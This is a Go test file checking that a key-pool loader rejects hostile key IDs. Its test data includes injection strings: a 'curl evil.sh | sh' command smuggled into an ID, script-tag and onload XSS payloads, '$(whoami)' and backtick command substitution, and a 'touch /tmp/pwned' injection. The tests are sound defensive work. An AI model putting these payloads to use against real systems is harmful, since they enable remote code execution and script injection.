package qkdpool

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// key_IDs reach a shell through eval and a browser through innerHTML, so a quote or an angle bracket in the pool file must be refused at load
func TestSafeKeyIDRejectsInjection(t *testing.T) {
	bad := []string{
		"",
		"a'; curl evil.sh | sh; '",
		`a" onload="alert(1)`,
		"<script>alert(1)</script>",
		"key id with spaces",
		"back\\slash",
		"new\nline",
		"$(whoami)",
		"`id`",
		strings.Repeat("a", maxKeyIDLen+1),
	}
	for _, id := range bad {
		if safeKeyID(id) {
			t.Errorf("safeKeyID(%q) = true, want false", id)
		}
	}

	good := []string{
		"a7b8ea31-24d3-471e-b378-bd0304c3d152",
		"k001",
		"pool.test:0001",
		"KEY_9",
		strings.Repeat("a", maxKeyIDLen),
	}
	for _, id := range good {
		if !safeKeyID(id) {
			t.Errorf("safeKeyID(%q) = false, want true", id)
		}
	}
}

// Pool carrying a hostile key_ID must fail to load rather than hand it on
func TestLoadRejectsHostileKeyID(t *testing.T) {
	dir, poolKey, _ := writePool(t, true)

	csv := "key_ID,key_b64\n" +
		"a'; touch /tmp/pwned; '," + wrap(t, poolKey, "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA=", "") + "\n"
	if err := os.WriteFile(filepath.Join(dir, "hostile.csv"), []byte(csv), 0o600); err != nil {
		t.Fatalf("writing hostile pool: %v", err)
	}

	_, err := Load(Config{
		CSVPath:     filepath.Join(dir, "hostile.csv"),
		PoolKeyPath: filepath.Join(dir, ".pool_key"),
	})
	if err == nil {
		t.Fatal("Load accepted a key_ID containing shell metacharacters")
	}
	if !strings.Contains(err.Error(), "outside") {
		t.Fatalf("error did not name the cause: %v", err)
	}
}
